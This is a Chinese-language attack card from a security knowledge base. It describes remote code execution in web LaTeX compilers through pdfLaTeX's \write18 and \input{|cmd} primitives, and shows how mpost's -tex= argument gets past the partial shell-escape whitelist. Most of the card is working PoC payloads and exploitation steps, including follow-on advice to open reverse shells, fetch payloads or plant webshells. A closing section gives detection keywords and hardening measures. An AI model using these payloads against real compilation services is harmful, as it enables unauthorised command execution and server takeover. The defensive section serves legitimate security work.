---
id: web-generic-latex-write18-shell-escape-mpost-rce
title: pdfLaTeX 命令执行：\write18 与 shell_escape_commands 白名单二进制、mpost -tex 参数注入 bash
type: scenario
domain: web
path: web/generic/latex
technique: latex-write18-shell-escape-mpost-rce
aliases:
- pdfLaTeX RCE
- write18 命令执行
- shell_escape_commands 绕过
- mpost -tex 命令执行
- TeX 文档编译 RCE
- \input 管道执行
tags:
- latex
- pdflatex
- mpost
- write18
- shell-escape
- rce
- document-compiler
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V799
  verified_at: '2026-11-15T05:09:36+08:00'
  notes: 已对照原文与36图核对：图9-11 \immediate\write18{uname -a} 与 strace 显示 execve(/bin/sh -c kpsewhich --imminent --pwn)；图13 x.tex 中 mpost -ini '-tex=bash -c {id;uname${IFS}-sm}>/tmp/pwn' 'x.mp' 与卡内 PoC 完全一致；图14 pdflatex 后 cat /tmp/pwn 输出 uid=0(root)，命令执行成立。原文配置 Ubuntu 16.04 shell_escape=p+白名单含 mpost，卡内边界已注明。未验证点：未本机复跑；原文无受影响版本区间，未设 affected_versions。
---

## 一句话结论

Web 端 LaTeX 编译服务若开启了 shell escape，用户可在 `.tex` 中用 `\immediate\write18{命令}` 或 `\input{|命令}` 让 pdflatex 把命令交给 shell 执行；即使配置为部分允许（`shell_escape=p`，只允许 `shell_escape_commands` 白名单中的二进制），也能借白名单里的 `mpost` 的 `-tex=` 参数传入 `bash -c '...'`，在「安全」配置下拿到命令执行。

## 原理

- **TeX 的 shell escape**：pdflatex 提供 `\write18{...}` 原语，把参数交给系统 shell 执行（`\immediate` 立即执行）；`\input{|命令}` 会执行命令并把标准输出作为 TeX 源读入。默认可能关闭（`shell_escape=f`），Web 编译服务为了支持某些宏包常会开启。
- **`shell_escape` 的三种状态**：`t` 完全开启，任意命令；`p` 部分开启，只允许 `shell_escape_commands` 列表中的程序；`f` 关闭。TeX Live 配置（原文 Ubuntu 16.04 的 `/usr/share/texmf/wb2c/texmf.cnf`）常见 `shell_escape = p` 与白名单 `bibtex,bibtex8,extractbb,kpsewhich,makeindex,mpost,repstopdf,...`。
- **白名单并不等于安全**：`\write18` 对白名单只检查「第一个程序名是否在列表」，之后参数完全可控；白名单中的程序若有能执行外部命令或读取文件的选项，就能突破限制。`mpost`（MetaPost）的 `-tex=<command line>` 用于指定处理标签时调用的 TeX 引擎，其值按命令行执行，因此 `-tex=bash -c '...'` 会直接启动 bash。
- **验证链**：先 `\immediate\write18{kpsewhich --imminent --pwn}` 并用 strace 观察 `execve("/bin/sh", ["sh","-c","kpsewhich --imminent --pwn"])`，证明 `\write18` 经 `/bin/sh -c` 调用白名单程序；再把命令换成 `mpost -ini "-tex=bash -c {id;uname${IFS}-sm}>/tmp/pwn" "x.mp"`，pdflatex 编译后 `/tmp/pwn` 中出现 `uid=0(root) ...`，命令执行完成。
- **`${IFS}` 的作用**：在受限制的命令串里用 `${IFS}` 代替空格，避免 shell 解析或参数拆分问题（shell 会把 `${IFS}` 展开为空白）。
- **完全开启时更直接**：`\immediate\write18{uname -a}` 或 `\immediate\write18{bash -c 'id > /tmp/pwn'}` 即可执行；`\input{|uname -a}` 把输出直接读进 PDF。
- **无回显时**：把结果写到 Web 可访问目录、通过 DNS/HTTP 外带，或用 `\input{|命令}` 将 stdout 渲染进 PDF 回显。

## 触发条件

- Web 服务把用户输入拼进 `.tex` 并调用 pdflatex，且 shell escape 未关闭（`shell_escape=t` 或 `p`）。
- 部分开启时，`shell_escape_commands` 白名单包含可被参数滥用的程序（本例 `mpost`；其它发行版可能包含 `repstopdf`、`bibtex8` 等），且目标安装了该程序。
- 编译进程有执行命令的权限；输出目录可写（写回显文件）或允许出网。
- 攻击者能提交原始 LaTeX（不被严格公式白名单过滤）。

## 利用步骤

1. 提交 `\immediate\write18{uname -a}` 或 `\immediate\write18{id}`，观察 PDF/响应/编译日志是否带出结果；若报错，进入部分开启场景。
2. 用 `\immediate\write18{kpsewhich --imminent --pwn}` 等无害参数测试白名单二进制能否执行，并结合 strace/编译日志确认 shell 调用。
3. 部分开启时用 mpost 绕过：
   ```
   \documentclass{minimal}
   \begin{document}
   \immediate\write18{mpost -ini "-tex=bash -c {id;uname${IFS}-sm}>/tmp/pwn" "x.mp"}
   \end{document}
   ```
4. 编译后读取 `/tmp/pwn`（若 Web 端不能直接读，可再写一个 `\input{/tmp/pwn}` 把它渲染进 PDF）。
5. 换成反弹 shell、下载后续载荷或写入 WebShell；无出网时用写文件 + 文件读取原语回显。

## PoC

```latex
\documentclass{article}
\begin{document}
\immediate\write18{uname -a}
\end{document}
```

```latex
\documentclass{minimal}
\begin{document}
\immediate\write18{mpost -ini "-tex=bash -c {id;uname${IFS}-sm}>/tmp/pwn" "x.mp"}
\end{document}
```

```latex
% \input 管道形式：执行命令并把 stdout 当 TeX 读入
\input{|uname -a}
```

原文截图：`strace -ff -e execve pdflatex x.tex` 显示 `execve("/bin/sh", ["sh","-c","kpsewhich --imminent --pwn"])`，随后 `pdflatex x.tex` 编译上述 mpost payload 后 `cat /tmp/pwn` 输出 `uid=0(root) gid=0(root) ...`；未在本机复跑。

## 变体与关联

- 变体：白名单里其它程序若有执行子命令/读取任意文件的选项也可利用；`repstopdf`、`bibtex8` 等在不同 TeX Live 版本的参数面需具体分析。
- 变体：`\input{|命令}` 与 `\write18` 等价，且在只需要回显 stdout 时更直接。
- 变体：完全开启 `shell_escape=t` 时不需要 mpost，直接执行任意命令。
- 关联：[[web-generic-latex-input-read-arbitrary-file-read]]（同一编译入口的任意文件读取；文件读取不依赖 shell escape，常与 RCE 组合做无回显外带）、[[web-generic-rce-shellshock-cgi-user-agent-env-function]]（另一类「编译/执行环境参数注入」RCE）。
- 边界：`shell_escape=f` 或白名单中无可滥用程序时失效；`-no-shell-escape` 参数可覆盖配置关闭；容器/seccomp 若禁止 fork/exec 则无法执行。原文配置为 Ubuntu 16.04 TeX Live，不同发行版默认值不同，需以目标 `texmf.cnf` 为准。

## 检测与防御

- 检测：提交的 LaTeX 中出现 `\write18`、`\immediate\write18`、`\input{|`、`mpost`、`-tex=`、`bash -c`、`${IFS}`；编译进程出现 `/bin/sh`、`bash`、`mpost` 子进程或异常出网。
- 防御：设置 `shell_escape=f` 或启动参数 `-no-shell-escape`；从 `shell_escape_commands` 中移除 mpost 等可执行外部命令的程序；不要把 pdflatex 直接暴露给不可信用户。
- 隔离：在容器/沙箱中编译，禁用网络、只挂载临时目录、以低权限用户运行，输出目录与敏感文件隔离；必要时用 seccomp/AppArmor 限制 execve。
- 加固：对用户输入做公式级白名单（禁止 `\write18`、`\input`、`\catcode` 等），但需注意黑名单可被 catcode/宏展开绕过，隔离仍是主要防线。
